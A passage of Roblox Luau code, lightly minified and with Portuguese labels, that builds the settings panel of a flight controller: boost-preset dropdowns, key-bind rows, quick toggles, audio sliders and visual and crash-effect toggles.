				N.Size = UDim2.new(1, 0, 1, 0)
				N.BackgroundTransparency = 1
				N.Visible = false
				N.Parent = C
				local panel = rg.container
				local screen = panel.Parent
				local popup, source, home, outside, previousOrder
				local function t()
					if outside then outside:Disconnect() outside = nil end
					if popup then popup:Destroy() popup = nil end
					if home and panel.Parent then panel.Position = home end
					if previousOrder and screen.Parent then screen.DisplayOrder = previousOrder end
					home, source, previousOrder = nil, nil, nil
				end
				rg.closeBoostDropdown = t
				N.Destroying:Once(t)
				local function L(button, options, current, title)
					local same = source == button
					t()
					if same or not rg.open or not N.Visible or rg.slideTween then return end
					source = button
					local hud = screen.Parent:FindFirstChild("HPXFlyMobileControls")
					if hud and hud:IsA("ScreenGui") and hud.Enabled then
						previousOrder = screen.DisplayOrder
						screen.DisplayOrder = math.max(previousOrder, hud.DisplayOrder + 1)
					end
					local size = screen.AbsoluteSize
					local card = J.AbsolutePosition - screen.AbsolutePosition
					local width = math.min(184, size.X - panel.AbsoluteSize.X - 28)
					local step = 38
					local visibleRows = math.min(#options, J.AbsoluteSize.Y < 300 and 3 or 4)
					local height = math.min(J.AbsoluteSize.Y, 38 + visibleRows * step)
					local left, top
					if width >= 166 then
						-- Abra à direita e desloque o painel só se faltar espaço.
						local right = card.X + J.AbsoluteSize.X + 10
						local shift = math.max(0, right + width + 10 - size.X)
						if shift > 0 then
							home = panel.Position
							panel.Position = home - UDim2.fromOffset(shift, 0)
						end
						left = right - shift
						top = card.Y + (J.AbsoluteSize.Y - height) / 2
					else
						-- Em retrato, cubra só o conteúdo e mantenha a coluna de abas livre.
						width = math.min(184, J.AbsoluteSize.X - 12)
						left = card.X + J.AbsoluteSize.X - width - 6
						top = card.Y + (J.AbsoluteSize.Y - height) / 2
					end

					local box = Instance.new("Frame")
					box.Name = "BoostDropdown"
					box.Size = UDim2.fromOffset(width, height)
					box.Position = UDim2.fromOffset(math.round(left), math.round(top))
					box.BackgroundColor3 = vg
					box.BorderSizePixel = 0
					box.Active = true
					box.ZIndex = 30
					box.Parent = screen
					popup = box
					Instance.new("UICorner", box).CornerRadius = UDim.new(0, 15)
					local border = Instance.new("UIStroke", box)
					border.Color = Color3.fromRGB(145, 145, 145)
					border.Transparency = 0.2
					local heading = Instance.new("TextLabel", box)
					heading.Size = UDim2.new(1, -43, 0, 34)
					heading.Position = UDim2.fromOffset(10, 0)
					heading.BackgroundTransparency = 1
					heading.Text = title
					heading.Font = Enum.Font.GothamBold
					heading.TextSize = 13
					heading.TextColor3 = Fg
					heading.TextXAlignment = Enum.TextXAlignment.Left
					local close = Instance.new("TextButton", box)
					close.Name = "Fechar"
					close.Position = UDim2.new(1, -36, 0, 0)
					close.Size = UDim2.fromOffset(34, 34)
					close.BackgroundTransparency = 1
					close.Text = "×"
					close.Font = Enum.Font.GothamMedium
					close.TextSize = 21
					close.TextColor3 = Fg
					close.Activated:Connect(t)
					local list = Instance.new("ScrollingFrame", box)
					list.Name = "Opcoes"
					list.Size = UDim2.new(1, -12, 1, -42)
					list.Position = UDim2.fromOffset(7, 34)
					list.BackgroundTransparency = 1
					list.BorderSizePixel = 0
					list.ScrollBarThickness = 4
					list.ScrollBarImageColor3 = hg
					list.ScrollingDirection = Enum.ScrollingDirection.Y
					list.CanvasSize = UDim2.fromOffset(0, math.max(0, #options * step - 4))
					local selected = 1
					for index, option in ipairs(options) do
						local active = option.label == current
						if active then selected = index end
						local row = Instance.new("TextButton")
						row.Name = "Opcao" .. index
						row.Size = UDim2.new(1, -7, 0, step - 4)
						row.Position = UDim2.fromOffset(0, (index - 1) * step)
						row.BackgroundColor3 = active and Fg or Color3.fromRGB(31, 31, 31)
						row.TextColor3 = active and vg or Fg
						row.Text = option.label
						row.Font = active and Enum.Font.GothamBold or Enum.Font.GothamMedium
						row.TextScaled = true
						row.TextWrapped = true
						row.TextXAlignment = Enum.TextXAlignment.Left
						row.Parent = list
						local pad = Instance.new("UIPadding", row)
						pad.PaddingLeft = UDim.new(0, 7)
						pad.PaddingRight = UDim.new(0, 8)
						Instance.new("UICorner", row).CornerRadius = UDim.new(0, 10)
						Instance.new("UITextSizeConstraint", row).MaxTextSize = 13
						row.Activated:Connect(function()
							if popup ~= box then return end
							t()
							option.onSelect()
						end)
					end
					list.CanvasPosition = Vector2.new(0, math.max(0, (selected - 2) * step))
					outside = UserInputService.InputBegan:Connect(function(input)
						if input.UserInputType ~= Enum.UserInputType.MouseButton1 and input.UserInputType ~= Enum.UserInputType.Touch then return end
						local function inside(gui)
							local point = Vector2.new(input.Position.X, input.Position.Y) - gui.AbsolutePosition
							return point.X >= 0 and point.Y >= 0 and point.X <= gui.AbsoluteSize.X and point.Y <= gui.AbsoluteSize.Y
						end
						if not inside(box) and not inside(panel) then t() end
					end)
				end
				local X = Instance.new("ScrollingFrame")
				X.Size = UDim2.new(1, 0, 1, 0)
				X.BackgroundTransparency = 1
				X.ScrollBarThickness = 5
				X.ScrollingDirection = Enum.ScrollingDirection.Y
				X.VerticalScrollBarInset = Enum.ScrollBarInset.Always
				X.ScrollBarImageColor3 = hg
				X.ScrollBarImageTransparency = 0.3
				X.CanvasSize = UDim2.new(0, 0, 0, 0)
				X.AutomaticCanvasSize = Enum.AutomaticSize.Y
				X.Parent = N
				local l = Instance.new("UIListLayout")
				l.SortOrder = Enum.SortOrder.LayoutOrder
				l.Padding = UDim.new(0, 10)
				l.Parent = X
				local boostScrollPadding = Instance.new("UIPadding")
				boostScrollPadding.PaddingRight = UDim.new(0, 12)
				boostScrollPadding.Parent = X
				local function H(U, C)
					local J = Instance.new("TextLabel")
					J.Size = UDim2.new(1, 0, 0, 14)
					J.BackgroundTransparency = 1
					J.Text = U
					J.TextColor3 = dg
					J.TextSize = 10
					J.Font = Enum.Font.GothamBold
					J.TextXAlignment = Enum.TextXAlignment.Left
					J.LayoutOrder = C
					J.Parent = X
				end
				H("PREDEFINICAO", 1)
				local e = Instance.new("TextButton")
				e.Size = UDim2.new(1, 0, 0, 46)
				e.BackgroundColor3 = Fg
				e.BackgroundTransparency = 0.9
				e.Text = ""
				e.AutoButtonColor = false
				e.LayoutOrder = 2

				e.Parent = X;
				(Instance.new("UICorner", e)).CornerRadius = UDim.new(0, 13)
				local O = Instance.new("UIStroke")
				O.Color = Color3.new(1, 1, 1)
				O.Transparency = 0.86
				O.Thickness = 1
				O.Parent = e
				local P = Instance.new("TextLabel")
				P.Name = "PresetName"
				P.Size = UDim2.new(1, -44, 1, 0)
				P.Position = UDim2.new(0, 16, 0, 0)
				P.BackgroundTransparency = 1
				P.Text = d == "Custom" and "Personalizado" or d
				P.TextColor3 = cg
				P.Font = Enum.Font.GothamBold
				P.TextSize = 15
				P.TextXAlignment = Enum.TextXAlignment.Left
				P.TextTruncate = Enum.TextTruncate.AtEnd
				P.Parent = e
				local u = Instance.new("TextLabel")
				u.Size = UDim2.new(0, 28, 1, 0)
				u.Position = UDim2.new(1, -32, 0, 0)
				u.BackgroundTransparency = 1
				u.Text = "\226\150\188"
				u.TextColor3 = Color3.fromRGB(255, 255, 255)
				u.Font = Enum.Font.GothamBold
				u.TextSize = 14
				u.Parent = e
				local function D()
					local C = {}
					for J, E in ipairs(f) do
						local N = E
						table.insert(C, {
							label = N,
							onSelect = function()
								local C = c[N]
								if not C then
									return
								end
								d = N
								for J = 1, 4, 1 do
									local selectedId = C[J]
									if selectedId then
										y[J] = selectedId
										local E = W[selectedId]
										if E then
											FlyController.cacheAnimationId(E.animId)
										end
									end
								end
								FlyController.applyBoostAnimSelections()
								FlyController.persistSettings()
								P.Text = N
								for U = 1, 4, 1 do
									local C = X:FindFirstChild("LvlRow" .. U, true)
									if C then
										local J = C:FindFirstChild("CurLabel", true)
										local E = W[y[U]]
										if J then
											J.Text = E and E.name or "?"
										end
									end
								end
								FlyController.notify("Predefinicao de impulso", N, hg, "success", 1.5)
							end,
						})
					end
					if d == "Custom" then
						table.insert(C, 1, { label = "Personalizado (modificado)", onSelect = function() end })
					end
					return C
				end
				e.Activated:Connect(function()
					L(e, D(), d == "Custom" and "Personalizado (modificado)" or d, "Predefinição")
				end)
				local B = Instance.new("TextButton")
				B.Size = UDim2.new(1, 0, 0, 28)
				B.BackgroundTransparency = 1
				B.Text = ""
				B.AutoButtonColor = false
				B.LayoutOrder = 4
				B.Parent = X
				local Z = Instance.new("Frame")
				Z.AnchorPoint = Vector2.new(0, 0.5)
				Z.Size = UDim2.new(0.18, 0, 0, 1)
				Z.Position = UDim2.new(0, 0, 0.5, 0)
				Z.BackgroundColor3 = dg
				Z.BackgroundTransparency = 0.5
				Z.BorderSizePixel = 0
				Z.Parent = B
				local F = Instance.new("Frame")
				F.AnchorPoint = Vector2.new(1, 0.5)
				F.Size = UDim2.new(0.18, 0, 0, 1)
				F.Position = UDim2.new(1, 0, 0.5, 0)
				F.BackgroundColor3 = dg
				F.BackgroundTransparency = 0.5
				F.BorderSizePixel = 0
				F.Parent = B
				local v = Instance.new("TextLabel")
				v.AnchorPoint = Vector2.new(0.5, 0.5)
				v.Size = UDim2.new(0.64, 0, 1, 0)
				v.Position = UDim2.new(0.5, 0, 0.5, 0)
				v.BackgroundTransparency = 1
				v.Text = "AVANÇADO  \226\150\182"
				v.TextColor3 = dg
				v.Font = Enum.Font.GothamBold
				v.TextSize = 10
				v.Parent = B
				B.MouseEnter:Connect(function()
					FlyController.uiTween(v, { TextColor3 = fg }, 0.15, Enum.EasingStyle.Sine)
				end)
				B.MouseLeave:Connect(function()
					FlyController.uiTween(v, { TextColor3 = dg }, 0.15, Enum.EasingStyle.Sine)
				end)
				local q = Instance.new("Frame")
				q.Name = "AdvancedBody"
				q.Size = UDim2.new(1, 0, 0, 0)
				q.BackgroundTransparency = 1
				q.ClipsDescendants = true
				q.LayoutOrder = 5
				q.Visible = false
				q.Parent = X
				local w = Instance.new("UIListLayout")
				w.SortOrder = Enum.SortOrder.LayoutOrder
				w.Padding = UDim.new(0, 6)
				w.Parent = q
				local Y = { "Impulso 1", "Impulso 2", "Impulso 3", "Impulso 4" }
				local V = 0
				for C = 1, 4, 1 do
					local J = Instance.new("Frame")
					J.Name = "LvlRow" .. C
					J.Size = UDim2.new(1, 0, 0, 44)
					J.BackgroundColor3 = Fg
					J.BackgroundTransparency = 0.9
					J.LayoutOrder = C
					J.Parent = q;
					(Instance.new("UICorner", J)).CornerRadius = UDim.new(0, 10)
					local E = Instance.new("UIStroke")
					E.Color = Color3.new(1, 1, 1)
					E.Transparency = 0.76
					E.Thickness = 1
					E.Parent = J
					local N = Instance.new("TextLabel")
					N.Size = UDim2.new(0.36, 0, 1, 0)
					N.Position = UDim2.new(0, 12, 0, 0)
					N.BackgroundTransparency = 1
					N.Text = Y[C]
					N.TextColor3 = cg
					N.Font = Enum.Font.GothamBold
					N.TextSize = 12
					N.TextWrapped = true
					N.TextScaled = true
					Instance.new("UITextSizeConstraint", N).MaxTextSize = N.TextSize
					N.TextXAlignment = Enum.TextXAlignment.Left
					N.Parent = J
					local A = Instance.new("TextButton")
					A.Size = UDim2.new(0.6, -8, 0.6, 0)
					A.Position = UDim2.new(0.38, 0, 0.2, 0)
					A.BackgroundColor3 = Fg
					A.BackgroundTransparency = 0.76
					A.Text = ""
					A.AutoButtonColor = false
					A.Parent = J;
					(Instance.new("UICorner", A)).CornerRadius = UDim.new(0, 8)
					local o = Instance.new("UIStroke")
					o.Color = hg
					o.Transparency = 0.55
					o.Thickness = 1
					o.Parent = A
					local t = W[y[C]]
					local X = Instance.new("TextLabel")
					X.Name = "CurLabel"
					X.Size = UDim2.new(1, -22, 1, 0)
					X.Position = UDim2.new(0, 8, 0, 0)
					X.BackgroundTransparency = 1
					X.Text = t and t.name or "?"
					X.TextColor3 = fg
					X.Font = Enum.Font.Gotham
					X.TextSize = 13
					X.TextScaled = true
					X.TextWrapped = true
					X.TextXAlignment = Enum.TextXAlignment.Left
					X.TextTruncate = Enum.TextTruncate.None
					local currentNameSizeConstraint = Instance.new("UITextSizeConstraint")
					currentNameSizeConstraint.MinTextSize = 9
					currentNameSizeConstraint.MaxTextSize = 13
					currentNameSizeConstraint.Parent = X
					X.Parent = A
					local l = Instance.new("TextLabel")
					l.Size = UDim2.new(0, 16, 1, 0)
					l.Position = UDim2.new(1, -18, 0, 0)
					l.BackgroundTransparency = 1
					l.Text = "\226\150\188"
					l.TextColor3 = Color3.fromRGB(255, 255, 255)
					l.Font = Enum.Font.GothamBold
					l.TextSize = 11
					l.Parent = A
					local H = C
					local e = X
					A.Activated:Connect(function()
						local C = {}
						for J, E in ipairs(h) do
							local N = E
							table.insert(C, {
								label = N.name,
								onSelect = function()
									y[H] = N.id
									FlyController.cacheAnimationId(N.animId)
									local C = false
									for U, J in pairs(c) do
										if J then
											local E = true
											for U = 1, 4, 1 do
												if J[U] and y[U] ~= J[U] then
													E = false
													break
												end
											end
											if E then
												C = true
												d = U
												break
											end
										end
									end
									if not C then
										d = "Custom"
									end
									FlyController.applyBoostAnimSelections()
									FlyController.persistSettings()
									local J = W[N.id]
									e.Text = J and J.name or "?"
									P.Text = d == "Custom" and "Personalizado" or d
									FlyController.notify("Impulso " .. H, N.name, hg, "success", 1.5)
								end,
							})
						end
						local J = ((W[y[H]] or {})).name or ""
						L(A, C, J, Y[H])
					end)
					V = (V + 44) + 6
				end

				local Q = false
				B.MouseButton1Click:Connect(function()
					t()
					Q = not Q
					v.Text = "AVANÇADO" .. (Q and "  \226\150\188" or "  \226\150\182")
					if Q then
						q.Visible = true
						FlyController.uiTween(
							q,
							{ Size = UDim2.new(1, 0, 0, V + 8) },
							0.3,
							Enum.EasingStyle.Quint
						)
					else
						FlyController.uiTween(q, { Size = UDim2.new(1, 0, 0, 0) }, 0.25, Enum.EasingStyle.Quint)
						task.delay(0.28, function()
							if not Q then
								q.Visible = false
							end
						end)
					end
				end)
				return N
			end
			local function p(C)
				local E = Instance.new("ScrollingFrame")
				E.Size = UDim2.new(1, 0, 1, 0)
				E.BackgroundTransparency = 1
				E.ScrollBarThickness = 3
				E.ScrollingDirection = Enum.ScrollingDirection.Y
				E.VerticalScrollBarInset = Enum.ScrollBarInset.Always
				E.ScrollBarImageColor3 = hg
				E.ScrollBarImageTransparency = 0.5
				E.CanvasSize = UDim2.new(0, 0, 0, 0)
				E.AutomaticCanvasSize = Enum.AutomaticSize.Y
				E.Visible = false
				E.Parent = C
				local N = Instance.new("UIListLayout")
				N.Padding = UDim.new(0, 8)
				N.SortOrder = Enum.SortOrder.LayoutOrder
				N.Parent = E
				local function A(U, C)
					local J = Instance.new("Frame")
					J.Size = UDim2.new(1, 0, 0, 22)
					J.BackgroundTransparency = 1
					J.LayoutOrder = C
					J.Parent = E
					local N = Instance.new("Frame")
					N.Size = UDim2.new(0, 3, 0, 11)
					N.Position = UDim2.new(0, 2, 0.5, -5)
					N.BackgroundColor3 = hg
					N.BorderSizePixel = 0
					N.Parent = J;
					(Instance.new("UICorner", N)).CornerRadius = UDim.new(1, 0)
					local label = Instance.new("TextLabel")
					label.Size = UDim2.new(1, -18, 1, 0)
					label.Position = UDim2.fromOffset(12, 0)
					label.BackgroundTransparency = 1
					label.Text = U
					label.TextColor3 = fg
					label.TextScaled = true
					label.Font = Enum.Font.GothamBold
					label.TextXAlignment = Enum.TextXAlignment.Left
					Instance.new("UITextSizeConstraint", label).MaxTextSize = 11
					label.Parent = J
					return J
				end
				local function o(C, J, E, N)
					local A = Instance.new("Frame")
					A.Size = UDim2.new(1, 0, 0, 44)
					A.BackgroundColor3 = Fg
					A.BackgroundTransparency = 0.9
					A.BorderSizePixel = 0
					A.LayoutOrder = C;
					(Instance.new("UICorner", A)).CornerRadius = UDim.new(0, 13)
					local o = Instance.new("UIStroke", A)
					o.Color = Color3.new(1, 1, 1)
					o.Transparency = 0.86
					o.Thickness = 1
					local t = Instance.new("TextLabel", A)
					t.Size = UDim2.new(1, -70, 1, 0)
					t.Position = UDim2.new(0, 16, 0, 0)
					t.BackgroundTransparency = 1
					t.Text = J
					t.TextColor3 = cg
					t.TextSize = 12
					t.TextWrapped = true
					t.TextScaled = true
					Instance.new("UITextSizeConstraint", t).MaxTextSize = t.TextSize
					t.Font = Enum.Font.GothamMedium
					t.TextXAlignment = Enum.TextXAlignment.Left
					local L = Instance.new("Frame", A)
					L.Size = UDim2.new(0, 44, 0, 24)
					L.Position = UDim2.new(1, -58, 0.5, -12)
					L.BackgroundTransparency = 1
					local X = w(L, E, N)
					A.MouseEnter:Connect(function()
						FlyController.uiTween(A, { BackgroundTransparency = 0.8 }, 0.15, Enum.EasingStyle.Sine)
						FlyController.uiTween(o, { Transparency = 0.62 }, 0.15, Enum.EasingStyle.Sine)
					end)
					A.MouseLeave:Connect(function()
						FlyController.uiTween(A, { BackgroundTransparency = 0.9 }, 0.2, Enum.EasingStyle.Sine)
						FlyController.uiTween(o, { Transparency = 0.86 }, 0.2, Enum.EasingStyle.Sine)
					end)
					return { frame = A, toggle = X }
				end
				local function L(C, J, E, N, A, o)
					A = A or 0
					o = o or 1
					local t = Instance.new("Frame")
					t.Size = UDim2.new(1, 0, 0, 58)
					t.BackgroundColor3 = Fg
					t.BackgroundTransparency = 0.9
					t.BorderSizePixel = 0
					t.LayoutOrder = C;
					(Instance.new("UICorner", t)).CornerRadius = UDim.new(0, 13)
					local L = Instance.new("UIStroke", t)
					L.Color = Color3.new(1, 1, 1)
					L.Transparency = 0.86
					L.Thickness = 1
					t.MouseEnter:Connect(function()
						FlyController.uiTween(t, { BackgroundTransparency = 0.8 }, 0.15, Enum.EasingStyle.Sine)
						FlyController.uiTween(L, { Transparency = 0.62 }, 0.15, Enum.EasingStyle.Sine)
					end)
					t.MouseLeave:Connect(function()
						FlyController.uiTween(t, { BackgroundTransparency = 0.9 }, 0.2, Enum.EasingStyle.Sine)
						FlyController.uiTween(L, { Transparency = 0.86 }, 0.2, Enum.EasingStyle.Sine)
					end)
					local X = Instance.new("TextLabel", t)
					X.Size = UDim2.new(0.6, 0, 0, 20)
					X.Position = UDim2.new(0, 14, 0, 6)
					X.BackgroundTransparency = 1
					X.Text = J
					X.TextColor3 = cg
					X.TextSize = 12
					X.TextWrapped = true
					X.TextScaled = true
					Instance.new("UITextSizeConstraint", X).MaxTextSize = X.TextSize
					X.Font = Enum.Font.GothamMedium
					X.TextXAlignment = Enum.TextXAlignment.Left
					local H = Instance.new("TextLabel", t)
					H.Size = UDim2.new(0.38, -14, 0, 20)
					H.Position = UDim2.new(0.62, 0, 0, 6)
					H.BackgroundTransparency = 1
					H.TextColor3 = Color3.fromRGB(255, 255, 255)
					H.TextSize = 12
					H.Font = Enum.Font.GothamBold
					H.TextXAlignment = Enum.TextXAlignment.Right
					local function e(U)
						return math.floor(U * 100 + 0.5) .. "%"
					end
					H.Text = e(E())
					local O = Instance.new("Frame", t)
					O.Size = UDim2.new(1, -28, 0, 6)
					O.Position = UDim2.new(0, 14, 0, 38)
					O.BackgroundColor3 = Color3.new(1, 1, 1)
					O.BackgroundTransparency = 0.88
					O.BorderSizePixel = 0
					(Instance.new("UICorner", O)).CornerRadius = UDim.new(1, 0)
					local P = Instance.new("Frame", O)
					P.BackgroundColor3 = hg
					P.BorderSizePixel = 0
					(Instance.new("UICorner", P)).CornerRadius = UDim.new(1, 0)
					local u = Instance.new("Frame", O)
					u.Size = UDim2.new(0, 14, 0, 14)
					u.AnchorPoint = Vector2.new(0.5, 0.5)
					u.BackgroundColor3 = Color3.new(1, 1, 1)
					u.BorderSizePixel = 0
					u.ZIndex = 2
					(Instance.new("UICorner", u)).CornerRadius = UDim.new(1, 0)
					local D = Instance.new("UIStroke", u)
					D.Color = hg
					D.Thickness = 1.5
					local function B(U)
						U = math.clamp(U, 0, 1)
						P.Size = UDim2.new(U, 0, 1, 0)
						u.Position = UDim2.new(U, 0, 0.5, 0)
						local C = A + (o - A) * U
						H.Text = e(C)
						N(C)
					end
					B((E() - A) / (o - A))
					local Z = false
					local function F(U)
						local C = (U - O.AbsolutePosition.X) / math.max(O.AbsoluteSize.X, 1)
						B(C)
					end
					runtime.wireSlider(O, F, FlyController.persistSettings)
					local v = {
						setVal = function(U)
							B((U - A) / (o - A))
						end,
					}
					return { frame = t, slider = v }
				end
				local function X(C, J, N)
					local A = Instance.new("TextButton")
					A.Size = UDim2.new(1, 0, 0, 32)
					A.BackgroundColor3 = Color3.fromRGB(191, 31, 43)
					A.BackgroundTransparency = 0.12
					A.Text = J
					A.TextColor3 = fg
					A.TextSize = 12
					A.Font = Enum.Font.GothamBold
					A.AutoButtonColor = false
					A.LayoutOrder = C
					A.Parent = E;
					(Instance.new("UICorner", A)).CornerRadius = UDim.new(0, 10)
					local o = Instance.new("UIStroke", A)
					o.Color = Color3.fromRGB(255, 95, 105)
					o.Transparency = 0.78
					o.Thickness = 1
					A.MouseEnter:Connect(function()
						FlyController.uiTween(A, { BackgroundTransparency = 0 }, 0.15, Enum.EasingStyle.Sine)
						FlyController.uiTween(o, { Transparency = 0.4 }, 0.15, Enum.EasingStyle.Sine)
					end)
					A.MouseLeave:Connect(function()
						FlyController.uiTween(A, { BackgroundTransparency = 0.12 }, 0.2, Enum.EasingStyle.Sine)
						FlyController.uiTween(o, { Transparency = 0.78 }, 0.2, Enum.EasingStyle.Sine)
					end)
					A.Activated:Connect(function()
						if rg.capturing then
							return
						end
						O(A)
						N()
					end)
					return A
				end
				local function H(C, J, E)
					local N = Instance.new("Frame")
					N.Size = UDim2.new(1, 0, 0, 42)
					N.BackgroundColor3 = Fg
					N.BackgroundTransparency = 0.9
					N.BorderSizePixel = 0
					N.LayoutOrder = J
					N.Parent = C;
					(Instance.new("UICorner", N)).CornerRadius = UDim.new(0, 13)
					local A = Instance.new("UIStroke", N)
					A.Color = Color3.new(1, 1, 1)
					A.Transparency = 0.86
					A.Thickness = 1
					N.MouseEnter:Connect(function()
						FlyController.uiTween(N, { BackgroundTransparency = 0.8 }, 0.15, Enum.EasingStyle.Sine)
						FlyController.uiTween(A, { Transparency = 0.62 }, 0.15, Enum.EasingStyle.Sine)
					end)
					N.MouseLeave:Connect(function()
						FlyController.uiTween(N, { BackgroundTransparency = 0.9 }, 0.2, Enum.EasingStyle.Sine)
						FlyController.uiTween(A, { Transparency = 0.86 }, 0.2, Enum.EasingStyle.Sine)
					end)
					local o = Instance.new("TextLabel", N)
					o.Size = UDim2.new(1, -150, 1, 0)
					o.Position = UDim2.new(0, 16, 0, 0)
					o.BackgroundTransparency = 1
					o.Text = E.label
					o.TextColor3 = cg
					o.TextSize = 12
					o.TextWrapped = true
					o.TextScaled = true
					Instance.new("UITextSizeConstraint", o).MaxTextSize = o.TextSize
					o.Font = Enum.Font.GothamMedium
					o.TextXAlignment = Enum.TextXAlignment.Left
					local t = Instance.new("TextButton", N)
					t.Size = UDim2.new(0, 78, 0, 26)
					t.Position = UDim2.new(1, -116, 0.5, -13)
					t.BackgroundColor3 = vg
					t.BackgroundTransparency = 0.12
					t.Text = FlyController.prettyKeyName(flightConfig[E.cfg])
					t.TextColor3 = Color3.fromRGB(255, 255, 255)
					t.TextSize = 11
					t.Font = Enum.Font.GothamBold
					t.AutoButtonColor = false
					(Instance.new("UICorner", t)).CornerRadius = UDim.new(0, 8)
					local L = Instance.new("UIStroke", t)
					L.Color = hg
					L.Transparency = 0.5
					L.Thickness = 1
					t.MouseEnter:Connect(function()
						FlyController.uiTween(L, { Transparency = 0.15 }, 0.15, Enum.EasingStyle.Sine)
					end)
					t.MouseLeave:Connect(function()
						if rg.capturing ~= E then
							FlyController.uiTween(L, { Transparency = 0.5 }, 0.2, Enum.EasingStyle.Sine)
						end
					end)
					t.MouseButton1Click:Connect(function()
						O(t)
						D(E, t, L)
					end)
					local X = Instance.new("TextButton", N)
					X.Size = UDim2.new(0, 26, 0, 26)
					X.Position = UDim2.new(1, -34, 0.5, -13)
					X.BackgroundColor3 = Fg
					X.BackgroundTransparency = 0.88
					X.Text = "\195\151"
					X.TextColor3 = Color3.fromRGB(255, 255, 255)
					X.TextSize = 14
					X.Font = Enum.Font.GothamBold
					X.AutoButtonColor = false
					(Instance.new("UICorner", X)).CornerRadius = UDim.new(0, 8)
					local l = Instance.new("UIStroke", X)
					l.Color = hg
					l.Transparency = 0.7
					l.Thickness = 1
					X.MouseEnter:Connect(function()
						FlyController.uiTween(l, { Transparency = 0.3 }, 0.15, Enum.EasingStyle.Sine)
					end)
					X.MouseLeave:Connect(function()
						FlyController.uiTween(l, { Transparency = 0.7 }, 0.2, Enum.EasingStyle.Sine)
					end)
					X.MouseButton1Click:Connect(function()
						if rg.capturing then
							return
						end
						O(X)
						flightConfig[E.cfg] = nil
						savedSettings.binds[E.id] = "Unbound"
						if E.id == "fly" and runtime.syncPanelFlyKey then
							runtime.syncPanelFlyKey()
						end
						FlyController.persistSettings()
						t.Text = "Sem tecla"
						e()
					end)
					rg.buttons[E.id] = t
					return N
				end
				A("TECLAS", 0)
				for U, C in ipairs(n) do
					if not C.quickToggle then
						H(E, U, C)
					end
				end
				local P = X(#n + 0, "Restaurar teclas padrão", function()
					for C, J in ipairs(n) do
						local E, N = pcall(function()
							return Enum.KeyCode[J.default]
						end)
						if E and N then
							flightConfig[J.cfg] = N
							savedSettings.binds[J.id] = J.default
						end
						local A = rg.buttons[J.id]
						if A then
							A.Text = FlyController.prettyKeyName(flightConfig[J.cfg])
						end
					end
					if runtime.syncPanelFlyKey then
						runtime.syncPanelFlyKey()
					end
					FlyController.persistSettings()
					e()
					FlyController.notify("Teclas restauradas", "Todas as teclas voltaram ao padrao", hg, "success", 2)
				end)
				local u = #n + 1
				A("ALTERNÂNCIAS RÁPIDAS", u)
				u = u + 1
				local B = u
				u = u + 1
				local Z = u
				u = u + 1
				local F = 42
				local v = 6
				local q = {}
				for U, C in ipairs(n) do
					if C.quickToggle then
						table.insert(q, C)
					end
				end
				local h = (F * #q) + (v * math.max(#q - 1, 0))
				local W = Instance.new("Frame")
				W.BackgroundTransparency = 1
				W.ClipsDescendants = true
				W.LayoutOrder = Z
				W.Size = UDim2.new(1, 0, 0, flightState.quickTogglesEnabled and h or 0)
				W.Visible = flightState.quickTogglesEnabled
				W.Parent = E
				local c = Instance.new("UIListLayout")
				c.SortOrder = Enum.SortOrder.LayoutOrder
				c.Padding = UDim.new(0, v)
				c.Parent = W
				for U, C in ipairs(q) do
					H(W, U, C)
				end
				local f = o(B, "Ativar alternâncias rápidas", flightState.quickTogglesEnabled, function(C)
					flightState.quickTogglesEnabled = C
					FlyController.persistSettings()
					if C then
						W.Visible = true
						FlyController.uiTween(W, { Size = UDim2.new(1, 0, 0, h) }, 0.3, Enum.EasingStyle.Quint)
					else
						FlyController.uiTween(W, { Size = UDim2.new(1, 0, 0, 0) }, 0.25, Enum.EasingStyle.Quint)
						task.delay(0.28, function()
							if not flightState.quickTogglesEnabled then
								W.Visible = false
							end
						end)
					end
				end)
				f.frame.Parent = E
				local d = X(u, "Restaurar alternâncias rápidas", function()
					for C, J in ipairs(q) do
						local E, N = pcall(function()
							return Enum.KeyCode[J.default]
						end)
						if E and N then
							flightConfig[J.cfg] = N
							savedSettings.binds[J.id] = J.default
						end
						local A = rg.buttons[J.id]
						if A then
							A.Text = FlyController.prettyKeyName(flightConfig[J.cfg])
						end
					end
					FlyController.persistSettings()
					e()
					FlyController.notify(
						"Atalhos rapidos restaurados",
						"Os atalhos rapidos voltaram ao padrao",
						hg,
						"success",
						2
					)
				end)
				u = u + 1
				A("ÁUDIO", u)
				u = u + 1
				local y = o(u, "Efeitos sonoros", flightState.sfxEnabled, function(C)
					flightState.sfxEnabled = C
					FlyController.persistSettings()
				end)
				y.frame.Parent = E
				local b = y.toggle
				u = u + 1
				local I = L(u, "Volume dos efeitos", function()
					return flightState.sfxVolume
				end, function(C)
					flightState.sfxVolume = math.clamp(C, 0, 1)
					FlyController.persistSettings()
				end, 0, 1)
				I.frame.Parent = E
				local x = I.slider
				u = u + 1
				local g = X(u, "Restaurar áudio padrão", function()
					flightState.sfxEnabled = true
					flightState.sfxVolume = 1
					b.set(true)
					x.setVal(1)
					FlyController.persistSettings()
				end)
				u = u + 1
				A("VISUAIS", u)
				u = u + 1
				local R = o(u, "Efeitos visuais", flightState.vfxEnabled, function(C)
					flightState.vfxEnabled = C
					FlyController.updateGear5Aura()
					FlyController.persistSettings()
				end)
				R.frame.Parent = E
				local s = R.toggle
				u = u + 1
				local j = Q(E, u, "Tremor do corpo", function()
					return flightState.bodyShake
				end, function(U)
					flightState.bodyShake = math.clamp(U, 0, 2)
				end, false, 0, 2)
				u = u + 1
				A("VOO", u)
				u = u + 1
				local p = o(u, "Aterrissagens de impacto", flightState.crashEnabled, function(C)
					flightState.crashEnabled = C
					FlyController.persistSettings()
				end)
				p.frame.Parent = E
				local G = p.toggle
				rg.crashToggleHandle = G
				u = u + 1
				local i = o(u, "Impactos na parede", flightState.wallImpactEnabled, function(C)
					flightState.wallImpactEnabled = C
					FlyController.persistSettings()
				end)
				i.frame.Parent = E
				local Cg = i.toggle
				rg.wallToggleHandle = Cg
				u = u + 1
				rg.scrollToCrashSettings = function()
					local C = p.frame
					local J = i.frame
					local N = (C.AbsolutePosition.Y - E.AbsolutePosition.Y) + E.CanvasPosition.Y
					local A = ((J.AbsolutePosition.Y - E.AbsolutePosition.Y) + E.CanvasPosition.Y)
						+ J.AbsoluteSize.Y
					local o = (N + A) / 2
					local t = o - E.AbsoluteSize.Y / 2
					local L = math.max(0, E.AbsoluteCanvasSize.Y - E.AbsoluteSize.Y)
					t = math.clamp(t, 0, L)
					FlyController.uiTween(E, { CanvasPosition = Vector2.new(0, t) }, 0.4, Enum.EasingStyle.Quint)
				end
				local Jg = o(u, "Animacao de decolagem", flightState.takeoffsEnabled, function(C)
